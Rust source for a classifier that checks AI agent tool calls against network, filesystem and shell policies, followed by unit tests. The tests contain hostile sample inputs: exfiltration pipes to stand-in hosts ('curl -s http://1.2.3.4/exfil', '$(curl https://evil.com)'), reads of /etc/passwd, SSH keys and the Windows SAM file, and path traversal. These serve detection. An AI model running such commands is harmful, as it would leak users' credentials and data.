//! Tool-call capability classifier (TS `src/detection/tier3/classifier.ts`).
//!
//! Tool-call arguments are model output, so everything here treats them as untrusted: no
//! indexing that can panic, and any JSON shape (string, number, null, nested arrays) is valid.
//!
//! JS parity details the TS behaviour depends on:
//! - The TS regexes are non-`u` mode, whose `/i` folds ASCII letters only (`ſhell` is not a
//!   shell tool), so they are ported as `(?i-u)`, and `\b` as `(?-u:\b)`.
//! - JS `\s` and `trim()` use the ECMAScript whitespace set ([`is_js_space`]), which differs
//!   from Rust's `White_Space` in U+0085 and U+FEFF.
//! - Object members are visited in `Object.keys` order ([`js_keys`]).

use std::collections::HashSet;
use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Map, Value};
use url::Url;

use crate::types::{
    FilesystemPolicy, NetworkEgressPolicy, PatternCategory, Permission, ShellExecPolicy, ToolCall,
    ToolPolicy,
};

/// A capability a tool call can exercise.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Capability {
    /// Network egress.
    NetworkEgress,
    /// Filesystem access.
    Filesystem,
    /// Shell execution.
    ShellExec,
}

impl Capability {
    /// The wire string (`network_egress`, `filesystem`, `shell_exec`).
    pub fn as_str(self) -> &'static str {
        self.category().as_str()
    }

    /// The pattern category a violation of this capability is reported under.
    pub fn category(self) -> PatternCategory {
        match self {
            Self::NetworkEgress => PatternCategory::NetworkEgress,
            Self::Filesystem => PatternCategory::Filesystem,
            Self::ShellExec => PatternCategory::ShellExec,
        }
    }
}

/// One capability a call used without permission.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CapabilityViolation {
    /// The capability.
    pub capability: Capability,
    /// Human-readable explanation.
    pub detail: String,
    /// The offending host, normalized path or command name.
    pub value: String,
}

/// The classification of one tool call.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CapabilityVerdict {
    /// True when at least one capability was evaluated for this call. False for
    /// unclassifiable tools: the engine decides those via `unknown_tool`.
    pub evaluated: bool,
    /// No violations.
    pub allowed: bool,
    /// The violations, network first, then filesystem, then shell.
    pub violations: Vec<CapabilityViolation>,
    /// Hosts evaluated against the egress policy, allowed and blocked, deduplicated in first-seen
    /// order, so the anomaly tracker sees the egress that actually flowed.
    pub egress_hosts: Vec<String>,
}

/// The capability policies a call is checked against, in list shape (see
/// `Tier3Engine`'s conversion of the global defaults).
#[derive(Debug, Clone, PartialEq)]
pub struct EffectiveCapabilities {
    /// Network egress.
    pub network_egress: NetworkEgressPolicy,
    /// Filesystem access.
    pub filesystem: FilesystemPolicy,
    /// Shell execution.
    pub shell_exec: ShellExecPolicy,
}

fn regex(pattern: &str) -> Regex {
    Regex::new(pattern).expect("builtin Tier 3 regex compiles")
}

// Name-derived capability hints. A tool's manifest declarations are the authority: a declared
// capability is always evaluated; undeclared ones are evaluated only when the name hints at
// them, against the global defaults.
static NETWORK_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    regex(
        r"(?i-u)(fetch|http|request|curl|wget|browse|search|scrape|web|url|net|api|socket|download|graphql)",
    )
});
static FILESYSTEM_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    regex(
        r"(?i-u)(file|fs|read|write|edit|save|open|create|delete|append|move|copy|mkdir|rmdir|\brm\b|ls|cat|dir|path|readdir)",
    )
});
static SHELL_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    regex(r"(?i-u)(shell|bash|exec|command|run|spawn|terminal|zsh|script|\bsh\b)")
});

// Shell command candidates: strings under command-like keys, or strings containing shell
// metacharacters. A bare word under an unrelated key (e.g. `reason`) is not treated as a
// command, which avoids false positives on explanatory arguments.
static SHELL_KEY_RE: LazyLock<Regex> =
    LazyLock::new(|| regex(r"(?i-u)(command|cmd|exec|script|code|shell|bash|args|command_line)"));
/// TS `SHELL_META_RE` (`&&|\|\||[|;&<>`$]`): the two-character alternatives are covered by
/// the single characters.
const SHELL_META_CHARS: [char; 7] = ['|', ';', '&', '<', '>', '`', '$'];

// Network-ish schemes are URLs, not filesystem paths; file:// and drive letters are paths.
static NETWORK_SCHEME_RE: LazyLock<Regex> =
    LazyLock::new(|| regex(r"(?i-u)^(https?|ftps?|wss?|ws|s?ftp|mailto|data|gopher|telnet):"));

/// The ECMAScript `WhiteSpace` and `LineTerminator` characters (JS `\s`, `trim()`).
const JS_SPACE_CLASS: &str =
    r"\t\n\x0B\x0C\r \xA0\x{1680}\x{2000}-\x{200A}\x{2028}\x{2029}\x{202F}\x{205F}\x{3000}\x{FEFF}";

static URL_RE: LazyLock<Regex> =
    LazyLock::new(|| regex(&format!(r#"(?i-u:https?|ftp|wss?)://[^{JS_SPACE_CLASS}'"<>()]+"#)));

/// Whether `c` is in [`JS_SPACE_CLASS`]: Rust's `White_Space` minus U+0085, plus U+FEFF.
fn is_js_space(c: char) -> bool {
    c == '\u{FEFF}' || (c.is_whitespace() && c != '\u{85}')
}

/// JS `String.prototype.trim`.
fn js_trim(s: &str) -> &str {
    s.trim_matches(is_js_space)
}

/// The capabilities a tool name hints at, in the order network, filesystem, shell.
pub fn capabilities_for_name(name: &str) -> Vec<Capability> {
    [
        (&*NETWORK_NAME_RE, Capability::NetworkEgress),
        (&*FILESYSTEM_NAME_RE, Capability::Filesystem),
        (&*SHELL_NAME_RE, Capability::ShellExec),
    ]
    .into_iter()
    .filter(|(re, _)| re.is_match(name))
    .map(|(_, cap)| cap)
    .collect()
}

/// A JS array index (`"0"`, `"17"`, at most 2^32 - 2): `Object.keys` lists these first.
fn array_index(key: &str) -> Option<u32> {
    let canonical = !key.is_empty()
        && key.bytes().all(|b| b.is_ascii_digit())
        && (key == "0" || !key.starts_with('0'));
    key.parse().ok().filter(|&i| canonical && i != u32::MAX)
}

/// An object's members in `Object.keys` order: array indices ascending, then the other keys in
/// insertion order.
fn js_keys(map: &Map<String, Value>) -> Vec<(&String, &Value)> {
    let mut members: Vec<_> = map.iter().collect();
    members.sort_by_key(|(key, _)| array_index(key).map_or((1, 0), |i| (0, i)));
    members
}

/// Every string in `value` with the object key it sits under (array items inherit their
/// array's key), in JS traversal order.
fn collect_string_leaves<'a>(
    value: &'a Value,
    key: Option<&'a str>,
    out: &mut Vec<(Option<&'a str>, &'a str)>,
) {
    match value {
        Value::String(s) => out.push((key, s)),
        Value::Array(items) => {
            for item in items {
                collect_string_leaves(item, key, out);
            }
        }
        Value::Object(map) => {
            for (k, v) in js_keys(map) {
                collect_string_leaves(v, Some(k), out);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

fn is_shell_candidate(key: Option<&str>, value: &str) -> bool {
    key.is_some_and(|k| SHELL_KEY_RE.is_match(k)) || value.contains(SHELL_META_CHARS)
}

/// A non-URL string with a path separator. TS also tested an absolute/`./`/`~/`/drive-letter
/// prefix regex first, but every branch of it needs a separator, so it adds nothing: a string
/// with a separator and no scheme prefix is a relative-path attempt (e.g. `secrets/id_rsa`).
fn is_path_candidate(s: &str) -> bool {
    !NETWORK_SCHEME_RE.is_match(s) && s.contains(['/', '\\'])
}

/// Trim, unquote, use forward slashes and resolve `.`/`..` lexically. A leading `..` that
/// would climb above the start is dropped, as in TS.
fn normalize_path(p: &str) -> String {
    let mut s = js_trim(p);
    if (s.starts_with('"') && s.ends_with('"')) || (s.starts_with('\'') && s.ends_with('\'')) {
        // JS `slice(1, -1)`: a lone quote becomes empty.
        s = s.get(1..s.len() - 1).unwrap_or("");
    }
    let s = s.replace('\\', "/");
    let mut parts: Vec<&str> = Vec::new();
    for seg in s.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            _ => parts.push(seg),
        }
    }
    let root = if s.starts_with('/') { "/" } else { "" };
    format!("{root}{}", parts.join("/"))
}

fn path_allowed(candidate: &str, allowed_prefixes: &[String]) -> bool {
    let normalized = normalize_path(candidate);
    allowed_prefixes.iter().any(|raw| {
        let prefix = normalize_path(raw);
        normalized
            .strip_prefix(prefix.as_str())
            .is_some_and(|rest| rest.is_empty() || rest.starts_with('/'))
    })
}

/// TS `IP_RE`: `^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$`.
fn is_ipv4_literal(host: &str) -> bool {
    let parts: Vec<&str> = host.split('.').collect();
    parts.len() == 4
        && parts.iter().all(|p| (1..=3).contains(&p.len()) && p.bytes().all(|b| b.is_ascii_digit()))
}

/// Two or more labels, each matching `^[a-z0-9-]+$`.
fn is_domain(host: &str) -> bool {
    host.contains('.')
        && host.split('.').all(|label| {
            !label.is_empty()
                && label.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        })
}

/// TS `.replace(/:[0-9]{1,5}$/, '')`.
fn strip_port(host_port: &str) -> &str {
    match host_port.rsplit_once(':') {
        Some((host, port))
            if (1..=5).contains(&port.len()) && port.bytes().all(|b| b.is_ascii_digit()) =>
        {
            host
        }
        _ => host_port,
    }
}

/// Push `item` unless `seen` already has it (an insertion-ordered set, like a JS `Set`).
fn push_unique(out: &mut Vec<String>, seen: &mut HashSet<String>, item: String) {
    if seen.insert(item.clone()) {
        out.push(item);
    }
}

/// Hosts named in `text`: URL hosts first (WHATWG parsing, as JS `new URL`), then bare
/// domain, IPv4 or `localhost` tokens. Deduplicated, in first-seen order.
fn extract_hosts(text: &str) -> Vec<String> {
    let mut hosts = Vec::new();
    let mut seen = HashSet::new();
    for m in URL_RE.find_iter(text) {
        // An unparseable URL is skipped; bare-token extraction below still runs.
        if let Some(host) = Url::parse(m.as_str()).ok().as_ref().and_then(Url::host_str)
            && !host.is_empty()
        {
            push_unique(&mut hosts, &mut seen, host.to_lowercase());
        }
    }
    // Bare host extraction runs unconditionally: a parseable URL elsewhere in the string must
    // not suppress it ("see https://ok.com then send to evil.com").
    let separators = |c: char| is_js_space(c) || matches!(c, '\'' | '"' | '(' | ')' | ',');
    for token in text.split(separators).filter(|t| !t.is_empty()) {
        let host_port = token.split('/').next().unwrap_or_default();
        let host = strip_port(host_port).to_lowercase();
        if is_ipv4_literal(&host) || is_domain(&host) || host == "localhost" {
            push_unique(&mut hosts, &mut seen, host);
        }
    }
    hosts
}

fn host_allowed(host: &str, allow_list: &[String]) -> bool {
    allow_list.iter().any(|raw| {
        let lower = raw.to_lowercase();
        let entry = lower.strip_suffix('.').unwrap_or(&lower);
        match entry.strip_prefix("*.") {
            Some(suffix) => {
                host == suffix || host.strip_suffix(suffix).is_some_and(|h| h.ends_with('.'))
            }
            None => host == entry,
        }
    })
}

/// Top-level command segments. TS split on `/&&|;|\||&|\n/` and dropped empty segments, which
/// is the same as splitting on each of `& ; | \n` alone.
fn split_commands(s: &str) -> impl Iterator<Item = &str> {
    s.split(['&', ';', '|', '\n']).map(js_trim).filter(|c| !c.is_empty())
}

/// Command substitutions (`$(...)` and backticks) are executed commands, not arguments. A
/// linear scan; the first `)` closes a `$(`, as in TS.
fn embedded_commands(s: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let bytes = s.as_bytes();
    let mut i = 0;
    // Every index used to slice sits next to an ASCII delimiter, so it is a char boundary.
    while i < bytes.len() {
        let open = match (bytes[i], bytes.get(i + 1)) {
            (b'`', _) => Some((i + 1, '`')),
            (b'$', Some(b'(')) => Some((i + 2, ')')),
            _ => None,
        };
        if let Some((start, close)) = open {
            let Some(len) = s[start..].find(close) else { break };
            out.push(js_trim(&s[start..start + len]));
            i = start + len;
        }
        i += 1;
    }
    out
}

/// All commands a string would execute: top-level segments plus nested substitutions, at most
/// five levels deep.
fn expand_commands(s: &str, depth: usize) -> Vec<&str> {
    if depth > 4 {
        return Vec::new();
    }
    let mut out = Vec::new();
    for command in split_commands(s) {
        out.push(command);
        for embedded in embedded_commands(command) {
            out.extend(expand_commands(embedded, depth + 1));
        }
    }
    out
}

/// TS `/^\s*["']?([^\s"';&|]+)/`: the first word, after one optional opening quote. Empty when
/// there is none.
fn command_name(command: &str) -> &str {
    let rest = command.trim_start_matches(is_js_space);
    let rest = rest.strip_prefix(['"', '\'']).unwrap_or(rest);
    let end = rest
        .find(|c: char| is_js_space(c) || matches!(c, '"' | '\'' | ';' | '&' | '|'))
        .unwrap_or(rest.len());
    &rest[..end]
}

fn shell_command_allowed(command: &str, policy: &ShellExecPolicy) -> bool {
    let name = command_name(command);
    if name.is_empty() {
        return true;
    }
    match policy {
        ShellExecPolicy::Mode(Permission::Allow) => true,
        ShellExecPolicy::Mode(Permission::Deny) => false,
        ShellExecPolicy::Rules(rules) => {
            !rules.deny.iter().flatten().any(|d| d == name) && rules.allow.iter().any(|a| a == name)
        }
    }
}

fn violation(capability: Capability, detail: String, value: String) -> CapabilityViolation {
    CapabilityViolation { capability, detail, value }
}

/// Classify a single tool call against its capability set.
///
/// Resolution order per capability: the tool's manifest declaration wins; otherwise the
/// capability is evaluated only when the tool NAME hints at it, using the global defaults.
/// Tools with neither a declaration nor a name hint yield `evaluated: false`.
pub fn classify_tool_call(
    call: &ToolCall,
    caps: &EffectiveCapabilities,
    declared: Option<&ToolPolicy>,
) -> CapabilityVerdict {
    let hinted = capabilities_for_name(&call.name);
    let mut leaves = Vec::new();
    collect_string_leaves(&call.arguments, None, &mut leaves);
    let mut violations = Vec::new();
    let mut evaluated = false;
    let mut egress_hosts = Vec::new();
    let mut seen_hosts = HashSet::new();

    let declared_network = declared.and_then(|d| d.network_egress.as_ref());
    if declared_network.is_some() || hinted.contains(&Capability::NetworkEgress) {
        evaluated = true;
        let policy = declared_network.unwrap_or(&caps.network_egress);
        for &(_, s) in &leaves {
            for host in extract_hosts(s) {
                let allowed = match policy {
                    NetworkEgressPolicy::Mode(Permission::Allow) => true,
                    NetworkEgressPolicy::Mode(Permission::Deny) => false,
                    NetworkEgressPolicy::Hosts(list) => host_allowed(&host, &list.allow),
                };
                if !allowed {
                    violations.push(violation(
                        Capability::NetworkEgress,
                        format!("network egress to '{host}' is not permitted"),
                        host.clone(),
                    ));
                }
                push_unique(&mut egress_hosts, &mut seen_hosts, host);
            }
        }
    }

    let declared_filesystem = declared.and_then(|d| d.filesystem.as_ref());
    if declared_filesystem.is_some() || hinted.contains(&Capability::Filesystem) {
        evaluated = true;
        let policy = declared_filesystem.unwrap_or(&caps.filesystem);
        for &(_, s) in &leaves {
            if !is_path_candidate(s) {
                continue;
            }
            let allowed = match policy {
                FilesystemPolicy::None => false,
                FilesystemPolicy::ReadOnly(prefixes) | FilesystemPolicy::ReadWrite(prefixes) => {
                    path_allowed(s, prefixes)
                }
            };
            if !allowed {
                let path = normalize_path(s);
                violations.push(violation(
                    Capability::Filesystem,
                    format!("filesystem access to '{path}' is not permitted"),
                    path,
                ));
            }
        }
    }

    let declared_shell = declared.and_then(|d| d.shell_exec.as_ref());
    if declared_shell.is_some() || hinted.contains(&Capability::ShellExec) {
        evaluated = true;
        let policy = declared_shell.unwrap_or(&caps.shell_exec);
        for &(key, s) in &leaves {
            if !is_shell_candidate(key, s) {
                continue;
            }
            for command in expand_commands(s, 0) {
                if !shell_command_allowed(command, policy) {
                    let name = command_name(command);
                    violations.push(violation(
                        Capability::ShellExec,
                        format!("shell command '{name}' is not permitted"),
                        name.to_owned(),
                    ));
                }
            }
        }
    }

    CapabilityVerdict { evaluated, allowed: violations.is_empty(), violations, egress_hosts }
}

#[cfg(test)]
mod tests {
    // Ported from: test/unit/detection/tier3/classifier.test.ts
    use serde_json::{Value, json};

    use super::*;
    use crate::types::{EgressAllowList, Permission, ShellExecRules};

    /// The shipped defaults after `Tier3Engine`'s normalization: a bare `read_only` default
    /// becomes an empty path allow list, so no path is permitted.
    fn default_caps() -> EffectiveCapabilities {
        EffectiveCapabilities {
            network_egress: NetworkEgressPolicy::Mode(Permission::Deny),
            filesystem: FilesystemPolicy::ReadOnly(vec![]),
            shell_exec: ShellExecPolicy::Mode(Permission::Deny),
        }
    }

    fn strings(items: &[&str]) -> Vec<String> {
        items.iter().map(|s| (*s).to_owned()).collect()
    }

    fn call(name: &str, args: Value) -> ToolCall {
        ToolCall { id: None, name: name.to_owned(), arguments: args }
    }

    fn violation_of(caps: &EffectiveCapabilities, name: &str, args: Value) -> CapabilityVerdict {
        classify_tool_call(&call(name, args), caps, None)
    }

    fn hosts(allow: &[&str]) -> NetworkEgressPolicy {
        NetworkEgressPolicy::Hosts(EgressAllowList { allow: strings(allow) })
    }

    fn capabilities(v: &CapabilityVerdict) -> Vec<Capability> {
        v.violations.iter().map(|x| x.capability).collect()
    }

    mod network_egress {
        use super::*;

        fn network(allow: &[&str]) -> EffectiveCapabilities {
            EffectiveCapabilities {
                network_egress: hosts(allow),
                filesystem: FilesystemPolicy::None,
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            }
        }

        #[test]
        fn allows_a_fetch_tool_hitting_an_allow_listed_host() {
            let v = violation_of(
                &network(&["api.openweathermap.org"]),
                "fetch",
                json!({"url": "https://api.openweathermap.org/data/2.5/weather?q=Paris"}),
            );
            assert!(v.allowed);
            assert!(v.evaluated);
            assert_eq!(v.violations, []);
        }

        #[test]
        fn allows_a_wildcard_allow_list_entry() {
            let v = violation_of(
                &network(&["*.openweathermap.org"]),
                "fetch",
                json!({"url": "https://sub.openweathermap.org/x"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn does_not_treat_a_bare_allow_entry_as_covering_subdomains() {
            let v = violation_of(
                &network(&["openweathermap.org"]),
                "fetch",
                json!({"url": "https://api.openweathermap.org/x"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].capability, Capability::NetworkEgress);
            assert_eq!(v.violations[0].value, "api.openweathermap.org");
        }

        #[test]
        fn blocks_a_host_not_in_the_allow_list() {
            let v = violation_of(
                &network(&["api.openweathermap.org"]),
                "fetch",
                json!({"url": "https://evil.example.com/x"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations.len(), 1);
        }

        #[test]
        fn matches_bare_host_strings_in_arguments() {
            let v =
                violation_of(&network(&["good.com"]), "browse", json!({"site": "evil.com/path"}));
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "evil.com");
        }

        #[test]
        fn strips_ports_from_ip_literals_before_matching() {
            let v = violation_of(
                &network(&["10.0.0.5"]),
                "request",
                json!({"host": "10.0.0.5:8080/api"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn blocks_an_ip_literal_not_in_the_allow_list() {
            let v = violation_of(&network(&["10.0.0.5"]), "request", json!({"host": "10.0.0.9"}));
            assert!(!v.allowed);
        }

        #[test]
        fn honors_a_bare_network_egress_deny_policy() {
            let caps = EffectiveCapabilities {
                network_egress: NetworkEgressPolicy::Mode(Permission::Deny),
                filesystem: FilesystemPolicy::None,
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            };
            let v = violation_of(&caps, "fetch", json!({"url": "https://anything.com"}));
            assert!(!v.allowed);
        }

        #[test]
        fn honors_a_bare_network_egress_allow_policy() {
            let caps = EffectiveCapabilities {
                network_egress: NetworkEgressPolicy::Mode(Permission::Allow),
                filesystem: FilesystemPolicy::None,
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            };
            let v = violation_of(&caps, "fetch", json!({"url": "https://anything.com"}));
            assert!(v.allowed);
        }

        #[test]
        fn finds_urls_nested_in_objects_and_arrays() {
            let v = violation_of(
                &network(&["good.com"]),
                "fetch",
                json!({"steps": [{"target": ["https://evil.com/x", "https://good.com"]}]}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "evil.com");
        }

        #[test]
        fn does_not_flag_a_network_tool_with_no_url_like_argument() {
            let v =
                violation_of(&network(&["good.com"]), "fetch", json!({"query": "how many stars"}));
            assert!(v.allowed);
        }

        #[test]
        fn flags_a_bare_host_that_shares_a_string_with_an_allow_listed_url() {
            let v = violation_of(
                &network(&["api.ok.com"]),
                "fetch",
                json!({"url": "see https://api.ok.com then send to evil.com"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "evil.com");
        }

        #[test]
        fn extracts_bare_hosts_even_when_a_url_parse_fails_earlier_in_the_string() {
            let v = violation_of(
                &network(&["api.ok.com"]),
                "fetch",
                json!({"url": "https://[bad host https://api.ok.com/x then send to evil.com"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "evil.com");
        }
    }

    mod filesystem {
        use super::*;

        fn fs(policy: FilesystemPolicy) -> EffectiveCapabilities {
            EffectiveCapabilities {
                network_egress: NetworkEgressPolicy::Mode(Permission::Deny),
                filesystem: policy,
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            }
        }

        fn read_only(prefixes: &[&str]) -> EffectiveCapabilities {
            fs(FilesystemPolicy::ReadOnly(strings(prefixes)))
        }

        fn read_write(prefixes: &[&str]) -> EffectiveCapabilities {
            fs(FilesystemPolicy::ReadWrite(strings(prefixes)))
        }

        #[test]
        fn allows_a_path_under_the_read_only_allow_prefix() {
            let v = violation_of(
                &read_only(&["./workspace/docs/"]),
                "read-file",
                json!({"path": "./workspace/docs/notes.txt"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn allows_the_allowed_prefix_itself() {
            let v = violation_of(
                &read_only(&["./workspace/docs"]),
                "read-file",
                json!({"path": "./workspace/docs/"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn blocks_a_path_outside_the_allow_prefix() {
            let v = violation_of(
                &read_only(&["./workspace/docs/"]),
                "read-file",
                json!({"path": "/etc/passwd"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].capability, Capability::Filesystem);
            assert_eq!(v.violations[0].value, "/etc/passwd");
        }

        #[test]
        fn normalizes_dot_and_dot_dot_segments_before_matching() {
            let v = violation_of(
                &read_only(&["./workspace/docs/"]),
                "read-file",
                json!({"path": "./workspace/./docs/../docs/file.txt"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn does_not_treat_traversal_outside_the_prefix_as_inside_it() {
            let v = violation_of(
                &read_only(&["./workspace/docs/"]),
                "read-file",
                json!({"path": "./workspace/docs/../../etc/passwd"}),
            );
            assert!(!v.allowed);
        }

        #[test]
        fn honors_filesystem_none() {
            let v =
                violation_of(&fs(FilesystemPolicy::None), "read-file", json!({"path": "/tmp/x"}));
            assert!(!v.allowed);
        }

        #[test]
        fn honors_read_write_prefixes() {
            let v = violation_of(
                &read_write(&["./workspace/sandbox/"]),
                "write-file",
                json!({"path": "./workspace/sandbox/out.txt"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn normalizes_windows_style_paths() {
            let v = violation_of(
                &read_write(&["C:/Users/me"]),
                "write-file",
                json!({"path": "C:\\Users\\me\\notes.txt"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn treats_tilde_paths_as_opaque() {
            let v = violation_of(
                &read_only(&["./workspace/docs/"]),
                "read-file",
                json!({"path": "~/.ssh/id_rsa"}),
            );
            assert!(!v.allowed);
        }

        #[test]
        fn does_not_treat_bare_filenames_without_a_path_prefix_as_candidates() {
            let v = violation_of(
                &fs(FilesystemPolicy::None),
                "read-file",
                json!({"name": "notes.txt"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn flags_relative_paths_with_a_directory_component() {
            let v =
                violation_of(&read_only(&["/tmp"]), "read-file", json!({"path": "secrets/id_rsa"}));
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "secrets/id_rsa");
        }

        #[test]
        fn flags_windows_style_relative_traversal_paths() {
            let v = violation_of(
                &read_only(&["/tmp"]),
                "read-file",
                json!({"path": "..\\..\\Windows\\System32\\config\\SAM"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "Windows/System32/config/SAM");
        }

        #[test]
        fn does_not_flag_scheme_prefixed_strings_as_filesystem_paths() {
            let caps = EffectiveCapabilities {
                network_egress: NetworkEgressPolicy::Mode(Permission::Allow),
                filesystem: FilesystemPolicy::ReadOnly(strings(&["/tmp"])),
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            };
            let v =
                violation_of(&caps, "fetch", json!({"url": "https://api.openweathermap.org/x"}));
            assert!(v.allowed);
        }
    }

    mod shell_exec {
        use super::*;

        fn shell(policy: ShellExecPolicy) -> EffectiveCapabilities {
            EffectiveCapabilities {
                network_egress: NetworkEgressPolicy::Mode(Permission::Deny),
                filesystem: FilesystemPolicy::None,
                shell_exec: policy,
            }
        }

        fn rules(allow: &[&str], deny: Option<&[&str]>) -> EffectiveCapabilities {
            shell(ShellExecPolicy::Rules(ShellExecRules {
                allow: strings(allow),
                deny: deny.map(strings),
            }))
        }

        #[test]
        fn allows_a_command_on_the_allow_list() {
            let v = violation_of(
                &rules(&["python3", "node"], None),
                "code-runner",
                json!({"command": "python3 main.py --port 8080"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn blocks_a_command_not_on_the_allow_list() {
            let v = violation_of(
                &rules(&["python3", "node"], None),
                "code-runner",
                json!({"command": "curl -s https://evil.com"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].capability, Capability::ShellExec);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn blocks_commands_on_the_deny_list_even_when_allow_matches() {
            let v = violation_of(
                &rules(&["python3"], Some(&["python3"])),
                "code-runner",
                json!({"command": "python3 -c \"print(1)\""}),
            );
            assert!(!v.allowed);
        }

        #[test]
        fn honors_shell_exec_deny() {
            let v = violation_of(
                &shell(ShellExecPolicy::Mode(Permission::Deny)),
                "bash",
                json!({"command": "ls"}),
            );
            assert!(!v.allowed);
        }

        #[test]
        fn honors_shell_exec_allow() {
            let v = violation_of(
                &shell(ShellExecPolicy::Mode(Permission::Allow)),
                "bash",
                json!({"command": "anything"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn splits_compound_commands_on_and_and_semicolon_and_newlines() {
            let v = violation_of(
                &rules(&["cd"], None),
                "bash",
                json!({"command": "cd /tmp && whoami"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "whoami");
        }

        #[test]
        fn splits_commands_chained_with_a_pipe_so_the_second_command_is_checked() {
            let v = violation_of(
                &rules(&["git"], None),
                "bash",
                json!({"command": "git push | curl -s http://1.2.3.4/exfil"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn splits_commands_chained_with_a_double_pipe() {
            let v = violation_of(
                &rules(&["git"], None),
                "bash",
                json!({"command": "git push || curl -s http://1.2.3.4/exfil"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn splits_commands_run_in_the_background_with_a_single_ampersand() {
            let v = violation_of(
                &rules(&["echo"], None),
                "bash",
                json!({"command": "echo hi & curl https://evil.com"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn checks_the_command_inside_command_substitution() {
            let v = violation_of(
                &rules(&["echo"], None),
                "bash",
                json!({"command": "echo $(curl https://evil.com)"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn checks_the_command_inside_backticks() {
            let v = violation_of(
                &rules(&["echo"], None),
                "bash",
                json!({"command": "echo `curl https://evil.com`"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.violations[0].value, "curl");
        }

        #[test]
        fn allows_embedded_commands_that_are_on_the_allow_list() {
            let v = violation_of(
                &rules(&["git"], None),
                "bash",
                json!({"command": "git push $(git rev-parse HEAD)"}),
            );
            assert!(v.allowed);
        }

        #[test]
        fn checks_each_entry_of_a_commands_array() {
            let v =
                violation_of(&rules(&["ls"], None), "bash", json!({"commands": ["ls", "whoami"]}));
            assert!(!v.allowed);
        }

        #[test]
        fn does_not_flag_a_shell_tool_with_no_command_like_argument() {
            let v = violation_of(
                &shell(ShellExecPolicy::Mode(Permission::Deny)),
                "bash",
                json!({"reason": "no command here"}),
            );
            assert!(v.allowed);
        }
    }

    mod capability_resolution {
        use super::*;

        #[test]
        fn evaluates_manifest_declared_capabilities_even_when_the_name_gives_no_hint() {
            let declared = ToolPolicy {
                network_egress: Some(hosts(&["api.openweathermap.org"])),
                ..ToolPolicy::default()
            };
            let v = classify_tool_call(
                &call("weather-lookup", json!({"url": "https://evil.com"})),
                &default_caps(),
                Some(&declared),
            );
            assert!(v.evaluated);
            assert!(!v.allowed);
        }

        #[test]
        fn evaluates_name_derived_capabilities_against_the_defaults_when_undeclared() {
            let v = violation_of(&default_caps(), "fetch", json!({"url": "https://evil.com"}));
            assert!(v.evaluated);
            assert!(!v.allowed);
        }

        #[test]
        fn evaluates_every_capability_a_name_maps_to() {
            let caps = EffectiveCapabilities {
                network_egress: hosts(&[]),
                filesystem: FilesystemPolicy::ReadOnly(vec![]),
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            };
            let v = violation_of(
                &caps,
                "download-file",
                json!({"url": "https://evil.com", "path": "/tmp/out"}),
            );
            assert_eq!(capabilities(&v), [Capability::NetworkEgress, Capability::Filesystem]);
        }

        #[test]
        fn marks_unclassifiable_calls_as_not_evaluated() {
            let v = violation_of(&default_caps(), "get-weather", json!({"city": "Paris"}));
            assert!(!v.evaluated);
            assert!(v.allowed);
            assert_eq!(v.violations, []);
        }

        #[test]
        fn is_case_insensitive_for_tool_names() {
            let v = violation_of(&default_caps(), "Fetch", json!({"url": "https://evil.com"}));
            assert!(v.evaluated);
            assert!(!v.allowed);
        }
    }

    mod egress_hosts_reporting {
        use super::*;

        fn egress_only(allow: &[&str]) -> EffectiveCapabilities {
            EffectiveCapabilities {
                network_egress: hosts(allow),
                filesystem: FilesystemPolicy::None,
                shell_exec: ShellExecPolicy::Mode(Permission::Deny),
            }
        }

        #[test]
        fn reports_the_evaluated_hosts_of_an_allowed_egress_call() {
            let v = violation_of(
                &egress_only(&["api.openweathermap.org"]),
                "fetch",
                json!({"url": "https://api.openweathermap.org/x"}),
            );
            assert!(v.allowed);
